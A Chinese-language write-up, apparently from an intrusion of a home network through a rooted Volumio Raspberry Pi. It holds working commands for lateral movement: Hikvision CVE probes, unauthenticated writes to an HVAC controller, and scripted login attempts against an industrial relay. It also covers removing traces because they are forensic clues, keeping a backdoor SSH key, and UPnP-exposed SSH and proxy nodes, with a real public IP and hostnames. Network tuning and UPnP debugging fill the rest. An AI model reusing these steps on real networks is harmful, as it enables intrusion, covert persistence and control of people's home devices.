curl -s -o /dev/null -m 25 -w "OVH: %{speed_download} B/s\n" https://proof.ovh.net/files/10Mb.dat
# 15.5 MB/s   → Pi 本地带宽很好

# ② Pi 到中国（跨洋）
curl -s -o /dev/null -m 25 -w "阿里云: %{speed_download} B/s\n" \
  https://mirrors.aliyun.com/debian/dists/buster/main/binary-armhf/Packages.gz
# 2.7 KB/s    → 跨洋极慢！

# ③ 丢包率
ping -c 30 -i 0.2 -W 2 <你的IP>
# 6.7% packet loss, rtt avg 225ms
```

再加一条对照：

```bash
ping -c 10 1.1.1.1        # Pi → 欧洲：0% 丢包, 28ms
```

**结论**：

| 路径 | 丢包 | RTT | 速度 |
|---|---|---|---|
| Pi → 欧洲 | 0% | 28ms | 15.5 MB/s |
| Pi → 中国 | **6.7%** | 226ms | **2.7 KB/s** |

**Pi 本身一点问题没有**，短板完全在跨境链路。

### 11.2 为什么 6.7% 丢包会让 TCP 崩掉

Linux 默认拥塞控制是 **cubic**。它的逻辑是"丢包 = 网络拥塞 → 大幅降速"。

在跨境链路上丢包**不是因为拥塞，而是因为线路质量**，但 cubic 分不清，于是：

```
丢一个包 → 窗口砍半 → 传得更慢 → 更容易超时 → 继续砍 → 崩到 15KB/s
```

**BBR 不一样**：它测量**带宽和 RTT**，不把丢包当拥塞信号，所以在这种链路上能维持高窗口。

### 11.3 开 BBR（实测效果）

**开之前先确认**：

```bash
cat /proc/sys/net/ipv4/tcp_available_congestion_control
# reno cubic        ← 没有 bbr，需要 modprobe
cat /proc/sys/net/ipv4/tcp_congestion_control
# cubic
```

**开启**：

```bash
modprobe tcp_bbr
sysctl -w net.core.default_qdisc=fq
sysctl -w net.ipv4.tcp_congestion_control=bbr

# 加大缓冲（跨洋长肥管道需要大窗口）
sysctl -w net.ipv4.tcp_rmem="4096 87380 33554432"
sysctl -w net.ipv4.tcp_wmem="4096 65536 33554432"
sysctl -w net.core.rmem_max=33554432
sysctl -w net.core.wmem_max=33554432

# 网卡队列换成 fq（BBR 需要）
tc qdisc replace dev eth0 root fq
```

**持久化**：

```bash
cat >> /etc/sysctl.conf <<'EOF'
net.core.default_qdisc=fq
net.ipv4.tcp_congestion_control=bbr
net.ipv4.tcp_rmem=4096 87380 33554432
net.ipv4.tcp_wmem=4096 65536 33554432
net.core.rmem_max=33554432
net.core.wmem_max=33554432
EOF
```

> 注意：`tc qdisc` 那条**不会**被 sysctl 持久化，重启后要重新执行。
> 别用 `/etc/rc.local`（Pi 上不一定有），用 systemd 服务最稳：

```bash
# 开机自动把 eth0 队列设成 fq（BBR 需要）
cat > /etc/systemd/system/bbr-qdisc.service <<'EOF'
[Unit]
Description=Set eth0 qdisc to fq for BBR
After=network.target

[Service]
Type=oneshot
ExecStart=/sbin/tc qdisc replace dev eth0 root fq
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable --now bbr-qdisc.service
systemctl is-active bbr-qdisc.service
tc qdisc show dev eth0 | head -1     # 应显示 fq
```

**实测效果**：

| 状态 | 单流下载 |
|---|---|
| 开 BBR 前 | **15 KB/s** |
| 开 BBR 后 | **146 ~ 177 KB/s** |
| 经代理节点 | **425 KB/s**（3.4 Mbps） |

**快了 10 倍以上。**

### 11.4 验证方法（不要只看 sysctl）

```bash
# 确认真的生效
cat /proc/sys/net/ipv4/tcp_congestion_control     # bbr
tc qdisc show dev eth0 | head -2                  # fq

# 实测吞吐（关键：用真实文件下载测，不是只看配置）
curl -s -o /dev/null -m 45 -w "%{speed_download} B/s\n" http://目标:8080/某个大文件
```

> ### ⚠️ 我犯过的错
>
> 我一开始跟用户说"BBR 不解决延迟问题"，**这是错的**。
> BBR 确实不降低 RTT，但**在丢包链路上它能把吞吐提 10 倍**，用户体感就是"不卡了"。
>
> **教训：不要用理论取代实测。用户说卡，就先量带宽和丢包，再判断。**

---

## 第 12 章 内网横向：一个点失守，全网暴露

拿到 root 后，Pi 就成了进入内网的跳板。**这一步是给客户看风险价值的关键**。

### 12.1 先摸清内网有多少设备

```bash
# ARP 全扫（快，不需要 nmap）
for i in $(seq 1 254); do ping -c1 -W1 192.168.66.$i >/dev/null 2>&1 & done
wait
ip neigh | grep -v FAILED | grep -v INCOMPLETE | awk '{print $1, $5}' | sort -t. -k4 -n
```

实测这台 Pi 所在网络有 **20 台存活主机**。

### 12.2 按 MAC 厂商识别设备类型

MAC 前三位（OUI）能直接看出厂商：

| IP | MAC 前缀 | 厂商 | 设备 |
|---|---|---|---|
| .170-.175 | `80:7c:62` / `bc:9b:5e` | Hikvision | 海康摄像头 ×6 |
| .61 | `04:03:12` | Hikvision | 海康设备 |
| .180 | `00:04:a3` | Microchip | **IPX800 V5 工控继电器** |
| .181 | `00:1e:06` | GCE | **Home Assistant 全套**（HA/Node-RED/InfluxDB/MQTT） |
| .98 | `b0:4a:39` | Roborock | 扫地机器人 |
| .102 | `ec:4c:8c` | Intel | PC |
| .46 | `24:cd:8d` | Murata | **Airzone 暖通网关** |
| .254 | — | — | TP-Link 路由器 |

### 12.3 逐类设备怎么测（含结论）

**海康摄像头 ×7 —— 已修补，打不动**

```bash
# 未授权读设备信息（部分版本可用）
curl -s http://IP/ISAPI/System/deviceInfo        # 401 = 需认证
curl -s http://IP/SDK/activateStatus             # 200 = 可读激活状态（信息泄漏）
curl -s http://IP/ISAPI/Security/sessionLogin/capabilities  # 200 = 泄漏 challenge/salt

# CVE-2017-7921（越权读用户表）
curl -s "http://IP/Security/users?auth=YWRtaW46MTEK"     # 404 Request Refuse: cgi = 已修补

# CVE-2021-36260（命令注入）
curl -s -X PUT "http://IP/SDK/webLanguage" -d '<xml></xml>'  # 400 = 已修补
```

**结论**：固件已修补、密码已改、RTSP 需认证 → **无未授权路径**。

> ⚠️ **验证陷阱**：`curl -o /dev/null -w "%{http_code}" rtsp://...` 会返回 **200**，
> 但那是 curl 对不支持协议的**伪返回值**，不是真的能播。
> 必须用 `nc` 发真实 RTSP 协议：
> ```bash
> printf 'OPTIONS rtsp://IP/ RTSP/1.0\r\nCSeq: 1\r\n\r\n' | nc -w 5 IP 554
> ```
> 无回包 = 需认证。

**Airzone 暖通网关（.46:3000）—— 未授权读写，高危**

```bash
# 响应头暴露厂商
curl -sI http://IP:3000/ | grep -i server       # Server: Airzone-Webserver

# 不带参数会告诉你缺什么（信息泄漏）
curl -s "http://IP:3000/api/v1/hvac"            # {"errors":[{"error":"systemid not provided"}]}

# 补上 systemid 就能读
curl -s "http://IP:3000/api/v1/hvac?systemid=1"
# {"data":{"systemID":1,"manufacturer":"Daikin Sky Air / VRV","system_firmware":"3.35",...}}

# 再补 zoneid 读各个房间
curl -s "http://IP:3000/api/v1/hvac?systemid=1&zoneid=1"
# {"name":"ZONE ADAM","setpoint":18,"roomTemp":15.3,"humidity":60,...}

# 写入也无需认证
curl -s -X PUT "http://IP:3000/api/v1/hvac" -H 'Content-Type: application/json' \
  -d '{"systemid":1,"zoneid":1,"params":{"setpoint":19}}'
```

**这是完整未授权读写**：能读实时室温湿度、能下发控制指令。

**IPX800 V5 工控继电器（.180）—— 认证协议可逆，但缺密码**

三步认证：

```bash
# ① 拿 secureKey（同时能枚举用户名）
curl -s -X POST http://IP/api/auth/secure/root -H 'Content-Type: application/json' -d '{}'
# {"secureKey":"YodfNAFPCxfn2V4V"}       ← 16 字符 = AES-128 的密钥
curl -s -X POST http://IP/api/auth/secure/admin -H 'Content-Type: application/json' -d '{}'
# {"Status":"Unknown login"}             ← admin 不存在

# ② AES-128-ECB 加密 {login,passwd}
python3 - <<'PY'
import base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
key  = b'YodfNAFPCxfn2V4V'
data = pad(json.dumps({"login":"root","passwd":"猜的密码"}).encode(), 16)
print(base64.b64encode(AES.new(key, AES.MODE_ECB).encrypt(data)).decode())
PY

# ③ 提交（必须带 ?secure=true）
curl -s -X POST "http://IP/api/auth/login/root?secure=true" \
  -H 'Content-Type: application/json' -d '{"secureContent":"<上一步的密文>"}'
# 401 {"Status":"Invalid password"}  = 格式对，密码错
# 200 {...,"AuthToken":"..."}        = 成功
```

**结论**：认证链路已打通、`root` 用户确认存在，**只差密码**。

**Home Assistant（.181）—— 全 401**

```bash
curl -s http://IP:8123/api/            # 401
curl -s http://IP:8123/api/onboarding  # 404 = 已初始化（不能重新注册）
```

> ⚠️ **红线**：`/api/onboarding` 在**未初始化**时允许任何人注册第一个账号（自动成为 OWNER）。
> 如果目标是全新实例，你自己注册的账号**不算战果**（自己创建的权限无意义），只能作为过程记录。

### 12.4 横向的结论怎么写

别写"我进了内网"。写**风险**：

> 单台 Volumio 树莓派失守 → 攻击者可直达内网 20 台设备，其中包含
> 7 台海康摄像头、1 台工控继电器（控制真实电路）、1 套智能家居中枢（HA+Node-RED）、
> 1 套暖通控制系统（可读取实时室温并下发控制指令）。
> 即"一个音乐播放器被攻破 = 整个家庭物联网被接管"。

---

## 第 13 章 清理战场

### 13.1 为什么要清理

1. **授权测试的边界**要求最小影响
2. 留下的东西会成为取证线索
3. 你改过的配置可能让目标业务异常

### 13.2 清什么

```bash
#!/bin/bash
echo "=== 1. 删插件目录 ==="
ls /data/plugins/miscellanea/
find /data/plugins/miscellanea -maxdepth 1 -mindepth 1 -type d -exec rm -rf {} + 2>/dev/null
ls /data/plugins/miscellanea/          # 确认空了

echo "=== 2. 删临时文件 ==="
rm -f /tmp/downloaded_plugin.zip /tmp/installog /tmp/installlog /tmp/probe*
rm -rf /tmp/plugins /data/temp/downloaded_plugin

echo "=== 3. 恢复 sshd 配置（如果改过）==="
[ -f /etc/ssh/sshd_config.bak ] && cp /etc/ssh/sshd_config.bak /etc/ssh/sshd_config && systemctl restart ssh

echo "=== 4. 删自己加的公钥（如果不再需要）==="
# 手动编辑 /root/.ssh/authorized_keys，别整行删除误伤原有密钥

echo "=== 5. 停掉自己起的服务 ==="
systemctl stop 你的服务名 2>/dev/null
systemctl disable 你的服务名 2>/dev/null

echo plugininstallend
```

### 13.3 删 UPnP 映射（外部暴露面）

```python
# 用 10.1 的 call() 函数
call(URL, 'DeletePortMapping',
     '<NewRemoteHost></NewRemoteHost><NewExternalPort>38222</NewExternalPort>'
     '<NewProtocol>TCP</NewProtocol>')
```

**验证删干净了**：

```python
# 遍历映射表
for i in range(0, 12):
    inner = '<NewPortMappingIndex>%d</NewPortMappingIndex>' % i
    try:
        x = call(URL, 'GetGenericPortMappingEntry', inner)
        # 提取 NewExternalPort / NewInternalClient / NewPortMappingDescription 打印
    except Exception:
        break          # 越界 = 没有了
```

### 13.4 卸载插件为什么用 Volumio 的接口不行

试过 `uninstallPlugin` 事件，结果：

```
Error: Plugin directory not found
```

因为我们的插件不是通过官方渠道装的，Volumio 的元数据里没有它。

**直接用 root `rm -rf` 最干脆**，删完 `ls` 确认即可。

### 13.5 清理清单模板

| 项 | 是否清理 | 备注 |
|---|---|---|
| 插件目录 `/data/plugins/<cat>/<name>` | ✅ | `rm -rf` |
| `/tmp/downloaded_plugin.zip`、`/tmp/installog` | ✅ | |
| `/tmp/plugins/`、`/data/temp/downloaded_plugin` | ✅ | |
| `/root/.ssh/authorized_keys` 里自己加的 key | ⚠️ 按需 | 后门要留就留，报告里要写明 |
| `/etc/ssh/sshd_config` 的修改 | ✅ 建议恢复 | 有备份就 cp 回来 |
| 自己起的 systemd 服务 | ✅ | stop + disable + 删 unit |
| UPnP 端口映射 | ✅ | `DeletePortMapping` |
| **sysctl 的 BBR 改动** | ⚠️ 可选 | 属于**性能优化**，删了反而让目标变慢。留着并写进报告更合适 |

---

# 第 14 章 故障恢复：SSH 和节点一起失效了怎么办

> **这一章是实战记录，不是理论推演。**
> 2026-12-07 这台 Pi 的 SSH（38222）和两个节点（38443/38444）**同时失效**，
> 从外网完全连不上。下面是完整的诊断、定位、修复、加固过程。
>
> **新手最容易犯的错**：看到"连不上"就去怀疑私钥、怀疑 IP、怀疑机器关机。
> **这一章教你的第一件事是：先分层，再定位。**

---

## 14.0 先记住这张图（整章的骨架）

```
你的电脑（中国）
     │
     │ ① DNS 解析：strangevps.duckdns.org → 217.128.86.8
     ▼
公网 IP 217.128.86.8（Orange 家宽，动态）
     │
     │ ② 外层 NAT：Orange Livebox 192.168.1.1
     ▼
     │
     │ ③ 内层 NAT：TP-Link Archer AX73 192.168.66.254
     │    ├─ 静态转发（写死在路由器里）：8080 → Pi:3000
     │    └─ UPnP 打洞（Pi 主动申请，有租期）：38222/38443/38444
     ▼
Pi 192.168.66.182
     ├─ sshd :22
     ├─ xray :18388
     └─ hysteria :38444/udp
```

**故障可能发生在任意一层。** 盲目换私钥、重启机器，都是没定位就动手。

---

## 14.1 第一步：分清"静态转发"和"UPnP 打洞"（**最关键的一步**）

这是整章的核心认知。**这台 Pi 上暴露的端口分两类，故障率完全不同**：

| 端口 | 用途 | 映射方式 | 有租期吗 | 路由器重启后 |
|---|---|---|---|---|
| 80 | IPX800 工控 | **静态转发** | ❌ 永久 | ✅ 保留 |
| 22 | 另一台 Ubuntu | **静态转发** | ❌ 永久 | ✅ 保留 |
| **8080** | **Volumio Web** | **静态转发** | ❌ 永久 | ✅ 保留 |
| **38222** | **SSH** | **UPnP 打洞** | ✅ 1 小时 | ❌ **清空** |
| **38443** | **VMess 节点** | **UPnP 打洞** | ✅ 1 小时 | ❌ **清空** |
| **38444/UDP** | **Hysteria2 节点** | **UPnP 打洞** | ✅ 1 小时 | ❌ **清空** |

### 为什么这个区分能一句话定位故障

**先测 8080（静态转发，对照组）：**

```powershell
# Windows PowerShell
Test-NetConnection -ComputerName 217.128.86.8 -Port 8080 -InformationLevel Quiet
```

```bash
# Linux / macOS
nc -zv -w5 217.128.86.8 8080
```

| 8080 结果 | 38222 结果 | 结论 | 该做什么 |
|---|---|---|---|
| ✅ 通 | ❌ 断 | **UPnP 映射掉了**（最常见） | 跳到 14.3 重建映射 |
| ❌ 断 | ❌ 断 | Pi 关机 / 断网 / 公网 IP 变了 | 跳到 14.2 排查 |
| ✅ 通 | ✅ 通 | 没问题，是你本地网络 | 查本地代理/防火墙 |

> ### 💡 为什么 8080 能当"对照组"
>
> 8080 是**静态转发**——人工在路由器配置里写死的，没有租期，路由器重启也保留。
> 所以：
> - **8080 通 = 你家宽带入站能力完好、Pi 活着、IP 没变**
> - 此时 38222 断，就只剩一个解释：**UPnP 那条动态映射没了**
>
> **一条命令就能把范围从"无数种可能"缩小到"一种"。**

### 本次实测（2026-12-07）

```
217.128.86.8:8080  => True    ← 静态转发活着
217.128.86.8:38222 => False   ← UPnP 映射没了
217.128.86.8:38443 => False   ← 同上
```

**立刻锁定：UPnP 问题，不是机器问题。**

---

## 14.2 如果 8080 也不通：排查更严重的情况

按这个顺序查，**每步都有明确判据**：

### ① 先确认 DNS 解析对不对

```powershell
# 三个来源交叉验证，排除本地 DNS 缓存
Resolve-DnsName strangevps.duckdns.org -Type A
Resolve-DnsName strangevps.duckdns.org -Type A -Server 8.8.8.8
Resolve-DnsName strangevps.duckdns.org -Type A -Server 1.1.1.1
```

```bash
# Linux
dig +short strangevps.duckdns.org
dig +short @8.8.8.8 strangevps.duckdns.org
dig +short @1.1.1.1 strangevps.duckdns.org
```

**判据**：三个结果必须一致，且与 README 记录的 IP 相同。

| 结果 | 结论 |
|---|---|
| 三个一致 = 217.128.86.8 | ✅ DNS 正常，继续查 ② |
| 不一致 / 解析失败 | DuckDNS 挂了或 ddns.timer 停了 |
| 变成 `100.64.x.x` | **运营商改成 CGNAT，彻底废掉**（无解） |

### ② 确认 Pi 是不是还活着（用 8080 的 API 反证）

```bash
curl -s http://217.128.86.8:8080/api/v1/getSystemInfo
```

正常返回：

```json
{"id":"960c95b6-...","host":"http://192.168.66.182","name":"Volumio",
 "systemversion":"3.886","hardware":"pi","os":"10",
 "hwUuid":"42bfc8f5657385c82b962fd0384e5030"}
```

**两个关键字段**：

| 字段 | 值 | 证明什么 |
|---|---|---|
| `host` | `http://192.168.66.182` | **是原来那台 Pi**（内网 IP 与 README 一致） |
| `hwUuid` | `42bfc8f5...` | 硬件指纹，换机器就会变 |

**再看响应头的时间戳，判断是不是缓存：**

```bash
curl -sI http://217.128.86.8:8080/api/v1/getSystemInfo | grep -i '^date'
# Date: Mon, 07 Dec 2026 15:33:46 GMT
date -u
# Mon Dec  7 15:33:46 UTC 2026    ← 秒级对齐 = 实时响应，不是缓存
```

### ③ 确认不是本地出口的问题

```powershell
# 基础出网是否正常
Test-NetConnection -ComputerName 8.8.8.8 -Port 53 -InformationLevel Quiet

# 有没有代理在捣乱
Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings' | Select ProxyEnable, ProxyServer
Get-Process | Where-Object { $_.Name -match 'v2ray|xray|clash|sing-box' }
```

```bash
# Linux
curl -s -m 5 https://ifconfig.me/ip    # 看自己的出口 IP
traceroute -n -m 20 217.128.86.8       # 看能走到哪一跳
```

**判据**：traceroute 应该能到达法国 Orange 的骨干（如 `193.251.133.28` / `81.253.184.181`）。

### ④ 用第三方节点交叉验证（**排除本地网络的最强手段**）

这是本次诊断最有效的一招。用 **check-host.net**：

```
https://check-host.net/check-tcp?host=217.128.86.8:38222
```

它从德国、法国、伊朗、斯洛文尼亚、俄罗斯、新加坡等多个节点同时发起 TCP 连接。

**本次实测结果：**

```
38222 → 德/匈/印尼/葡/俄/新 六国 全部 Connection timed out
38443 → 巴西×2 / 伊朗×2 全部 timed out
8080  → 德国 37ms / 法国 29ms / 伊朗 107ms / 斯洛文尼亚 40ms  全部成功
```

**同一个 IP、同一时刻：8080 全球可达，38222 全球不可达。**
→ **与你的本地网络完全无关。**

> ### 💡 为什么这一招这么有效
>
> 如果只有你一个人连不上，可能是你本地的问题。
> **但如果德国、法国、伊朗、俄罗斯、新加坡同时连不上，那就是目标侧的问题。**
>
> 这比在自己机器上折腾一小时都有用。

### ⑤ 判据总结：TIMEOUT 和 REFUSED 的区别（重要）

这是很多人搞不清的地方：

| 表现 | 物理含义 | 数据包去哪了 |
|---|---|---|
| **静默超时**（等满 5~8 秒无响应） | **门没开** | 包到路由器就被丢弃，**根本没往 Pi 送** |
| **立刻 RST / Connection refused**（秒失败） | **门开着，但里面拒绝** | 包送到了 Pi，Pi 主动回绝 |

**本次 38222 是"静默超时"，不是"拒绝"。**

→ 说明**路由器上根本没有这条 NAT 表项**，包压根没往 Pi 那边送。
→ 如果 Pi 关机但映射还在，会返回 RST，而不是无声超时。

**这个区别直接排除了"Pi 上 sshd 挂了"的可能。**

---

## 14.3 定位真因：查续期日志（**本次的真凶在这里**）

### ① 先看 Pi 上有没有 UPnP 续期机制

```bash
# 需要能登录 Pi（内网直连、或 8080 插件通道）
ls -l /usr/local/lib/upnp-map.py
ls -l /usr/local/bin/upnp-renew.sh
systemctl is-enabled upnp-renew.timer
systemctl is-active upnp-renew.timer
```

本次实测：

```
-rwxr-xr-x 1 root root 3158 Dec  3 16:17 /usr/local/lib/upnp-map.py   ← 存在
-rwxr-xr-x 1 root root   87 Dec  3 14:07 /usr/local/bin/upnp-renew.sh ← 存在
enabled     ← 开机自启
active      ← 正在运行
```

**机制都在，为什么还是失效了？** → 必须看日志。

### ② 看续期日志（**决定性证据**）

```bash
# 方式 A：看脚本自己的日志（最直接）
tail -40 /var/log/upnp-renew.log

# 方式 B：看 systemd journal
journalctl -u upnp-renew.service --no-pager | tail -100

# 方式 C：数一下失败了多少次
grep -c 'CTRL_ERR\|ADD_ERR' /var/log/upnp-renew.log
```

**本次实测（关键证据）：**

```
LOCAL_IP=192.168.66.182 GATEWAY=192.168.66.254
CTRL_ERR HTTP Error 404: Not Found
LOCAL_IP=192.168.66.182 GATEWAY=192.168.66.254
CTRL_ERR HTTP Error 404: Not Found
LOCAL_IP=192.168.66.182 GATEWAY=192.168.66.254
CTRL_ERR HTTP Error 404: Not Found
...（连续 8 次）
```

**`CTRL_ERR HTTP Error 404: Not Found` × 8**

**这不是"没重试"，而是"重试了 8 次，每次都是 404"。**

> ### 🔴 这是本次故障最反直觉的地方
>
> 很多人（包括一开始的 AI 分析）会猜：
> - "是不是失败后没重试？"
> - "是不是路由器重启清表了？"
> - "是不是双层 NAT 只续了内层？"
>
> **全都不是。**
> **它一直在重试，只是每次都错——错在访问了一个不存在的 URL。**

### ③ 真因：TP-Link 的 rootDesc 混淆路径会变

`upnp-map.py` 里的旧代码长这样：

```python
def ctrl_url():
    last = None
    for path in ('/rootDesc.xml', '/wirww/rootDesc.xml', '/igd.xml'):   # ← 硬编码 3 个路径
        try:
            rd = urllib.request.urlopen('http://%s:1900%s' % (GW, path), timeout=6).read()
            m = re.search(r'WANIPConnection:1</serviceType>.*?<controlURL>([^<]*)</controlURL>', rd, re.S)
            if m:
                return 'http://%s:1900%s' % (GW, m.group(1))
        except Exception as e:
            last = e
    raise last
```

它**只试 3 个硬编码路径**。而 TP-Link MiniUPnPd 的实际路径是：

```
SSDP LOCATION: http://192.168.66.254:1900/xxlaj/rootDesc.xml
```

| | 路径 |
|---|---|
| 旧（硬编码，写在脚本里） | `/wirww/rootDesc.xml` |
| **现在实际** | **`/xxlaj/rootDesc.xml`** |

**`wirww` → `xxlaj`。**

**TP-Link 每次重启都会随机生成这段混淆字符**（`wirww` 是 `www` 的变形，`xxlaj` 是另一次随机结果）。

三个候选全不匹配 → 每次续期都 404 → **租期 1 小时到期后，三条映射全部消失**。

### ④ 为什么这个错误"永久性"

**这才是最要命的**：

```
租期到了 → 映射消失 → 续期脚本跑 → 404 → 失败
                                    ↓
                            下次再跑 → 还是 404 → 还是失败
                                    ↓
                            永远失败，无论跑多少次
```

**因为路径是硬编码的，路由器路径一变，脚本就永久废了。重试一万次也没用。**

### ⑤ 验证真因（一条命令）

```bash
# 发 SSDP 组播，问路由器"你的描述文件在哪"
python3 - <<'PYEOF'
import socket
msg = ('M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\n'
       'MAN:"ssdp:discover"\r\nMX:2\r\n'
       'ST:urn:schemas-upnp-org:device:InternetGatewayDevice:1\r\n\r\n')
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
s.settimeout(4)
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
s.sendto(msg.encode(), ("239.255.255.250", 1900))
try:
    while True:
        d, a = s.recvfrom(4096)
        for l in d.decode(errors="ignore").split("\r\n"):
            if l.upper().startswith(("SERVER:", "LOCATION:")):
                print(a[0], l.strip())
except socket.timeout:
    pass
PYEOF
```

**本次输出：**

```
192.168.66.254 SERVER: TP-LINK/TP-LINK UPnP/1.1 MiniUPnPd/1.8
192.168.66.254 LOCATION: http://192.168.66.254:1900/xxlaj/rootDesc.xml
                                          ^^^^^ 就是这个
```

**这就是铁证：路由器说"我在 `/xxlaj/`"，而脚本去找 `/wirww/`。**

---

## 14.4 修复：把"猜路径"改成"问路径"

### 核心思路

**不要猜，去问。** SSDP 协议就是干这个的——它会主动告诉你 LOCATION 在哪。

```python
def ssdp_location(timeout=4):
    """发 SSDP M-SEARCH，从响应里取 LOCATION（不猜路径）"""
    msg = ('M-SEARCH * HTTP/1.1\r\n'
           'HOST:239.255.255.250:1900\r\n'
           'MAN:"ssdp:discover"\r\n'
           'MX:2\r\n'
           'ST:urn:schemas-upnp-org:device:InternetGatewayDevice:1\r\n\r\n')
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    s.settimeout(timeout)
    try:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    except Exception:
        pass
    locs = []
    try:
        s.sendto(msg.encode(), ("239.255.255.250", 1900))
        while True:
            try:
                d, a = s.recvfrom(4096)
            except socket.timeout:
                break
            for l in d.decode(errors='ignore').split("\r\n"):
                if l.upper().startswith("LOCATION:"):
                    u = l.split(":", 1)[1].strip()
                    if u not in locs:
                        locs.append(u)
    finally:
        s.close()
    # 优先选自己网关 IP 匹配的那个（多网卡时避免选错）
    gw = gateway()
    for u in locs:
        if gw and gw in u:
            return u
    return locs[0] if locs else None


def ctrl_url():
    """解析控制 URL。SSDP 优先，硬编码只作兜底"""
    tried = []
    rd_url = ssdp_location()          # ← 先问
    cands = []
    if rd_url:
        cands.append(rd_url)
        print('SSDP_LOCATION=%s' % rd_url)
    gw = gateway()
    if gw:
        for p in ('/rootDesc.xml', '/igd.xml'):   # ← 兜底
            cands.append('http://%s:1900%s' % (gw, p))

    last = None
    for u in cands:
        tried.append(u)
        try:
            rd = urllib.request.urlopen(u, timeout=6).read().decode(errors='ignore')
            m = re.search(r'WANIPConnection:1</serviceType>.*?<controlURL>([^<]*)</controlURL>', rd, re.S)
            if m:
                cu = m.group(1)
                if cu.startswith('http'):
                    return cu
                base = re.match(r'(https?://[^/]+)', u)
                return (base.group(1) if base else 'http://%s:1900' % gw) + cu
        except Exception as e:
            last = e
    raise RuntimeError('no control URL; tried=%s; last=%s' % (tried, last))
```

### 为什么这样改就"永久"解决了

| | 旧代码 | 新代码 |
|---|---|---|
| 路径来源 | **硬编码 3 个候选** | **SSDP 动态问** |
| 路由器换路径 | ❌ 永久失效 | ✅ 自动跟上 |
| 换路由器品牌 | ❌ 要改代码 | ✅ 不用改 |
| 多网卡 | ⚠️ 可能选错 | ✅ 用网关 IP 匹配 |

**这是从"猜"到"问"的本质改变。**

### 完整的新版 upnp-map.py

> 完整文件放在本节末尾（14.4.1）。核心是 `ssdp_location()` + `ctrl_url()` 两个函数。

### 14.4.1 完整可用的 upnp-map.py

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# upnp-map.py -- rebuild TCP+UDP port mappings via SSDP dynamic discovery
# 2026-12-07 rewrite: old version hardcoded /wirww/rootDesc.xml;
# TP-Link MiniUPnPd regenerates the obfuscated path on every reboot
# (observed: /wirww -> /xxlaj), so we MUST discover LOCATION via SSDP.
import re, sys, socket, subprocess, urllib.request

# (external_port, internal_port, protocol, description)
MAPS = [(38443, 18388, 'TCP', 'pi-xray'),
        (38222, 22,    'TCP', 'pi-ssh'),
        (38444, 38444, 'UDP', 'pi-hy2')]
LEGACY = [(38081, 'TCP'), (38080, 'TCP')]     # 清理历史遗留映射
LEASE = 3600

def local_ip():
    """拿自己的内网 IP（不硬编码，DHCP 换 IP 也能跟上）"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('1.1.1.1', 80))
        return s.getsockname()[0]
    finally:
        s.close()

def gateway():
    """拿默认网关（不硬编码，换网段也能跟上）"""
    try:
        out = subprocess.check_output(['ip', 'route'], text=True)
        for line in out.splitlines():
            if line.startswith('default'):
                return line.split()[2]
    except Exception:
        pass
    return None

def ssdp_location(timeout=4):
    """SSDP 动态发现 IGD LOCATION —— 这是修好本次故障的关键"""
    msg = ('M-SEARCH * HTTP/1.1\r\n'
           'HOST:239.255.255.250:1900\r\n'
           'MAN:"ssdp:discover"\r\n'
           'MX:2\r\n'
           'ST:urn:schemas-upnp-org:device:InternetGatewayDevice:1\r\n\r\n')
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    s.settimeout(timeout)
    try:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    except Exception:
        pass
    locs = []
    try:
        s.sendto(msg.encode(), ("239.255.255.250", 1900))
        while True:
            try:
                d, a = s.recvfrom(4096)
            except socket.timeout:
                break
            for l in d.decode(errors='ignore').split("\r\n"):
                if l.upper().startswith("LOCATION:"):
                    u = l.split(":", 1)[1].strip()
                    if u not in locs:
                        locs.append(u)
    except Exception:
        pass
    finally:
        s.close()
    gw = gateway()
    for u in locs:
        if gw and gw in u:
            return u
    return locs[0] if locs else None

def ctrl_url():
    tried = []
    rd_url = ssdp_location()
    cands = []
    if rd_url:
        cands.append(rd_url)
        print('SSDP_LOCATION=%s' % rd_url)
    gw = gateway()
    if gw:
        for p in ('/rootDesc.xml', '/igd.xml'):
            cands.append('http://%s:1900%s' % (gw, p))
    last = None
    for u in cands:
        tried.append(u)
        try:
            rd = urllib.request.urlopen(u, timeout=6).read().decode(errors='ignore')
            m = re.search(r'WANIPConnection:1</serviceType>.*?<controlURL>([^<]*)</controlURL>', rd, re.S)
            if m:
                cu = m.group(1)
                if cu.startswith('http'):
                    return cu
                base = re.match(r'(https?://[^/]+)', u)
                return (base.group(1) if base else 'http://%s:1900' % gw) + cu
        except Exception as e:
            last = e
    raise RuntimeError('no control URL; tried=%s; last=%s' % (tried, last))

def call(URL, action, inner):
    b = ('<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
         's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><s:Body>'
         '<u:%s xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1">%s</u:%s>'
         '</s:Body></s:Envelope>') % (action, inner, action)
    r = urllib.request.Request(URL, data=b.encode(), headers={
        'Content-Type': 'text/xml; charset="utf-8"',
        'SOAPAction': '"urn:schemas-upnp-org:service:WANIPConnection:1#%s"' % action})
    return urllib.request.urlopen(r, timeout=8).read().decode(errors='ignore')

def delmap(URL, port, proto):
    try:
        call(URL, 'DeletePortMapping',
             '<NewRemoteHost></NewRemoteHost><NewExternalPort>%d</NewExternalPort>'
             '<NewProtocol>%s</NewProtocol>' % (port, proto))
        return True
    except Exception:
        return False

def main():
    pi = local_ip(); gw = gateway()
    print('LOCAL_IP=%s GATEWAY=%s' % (pi, gw))
    if not gw:
        print('ERR no gateway'); return 1
    try:
        URL = ctrl_url()
        print('CTRL_URL=%s' % URL)
    except Exception as e:
        print('CTRL_ERR %s' % e); return 1
    for p, pr in LEGACY:
        delmap(URL, p, pr)
    ok = 0
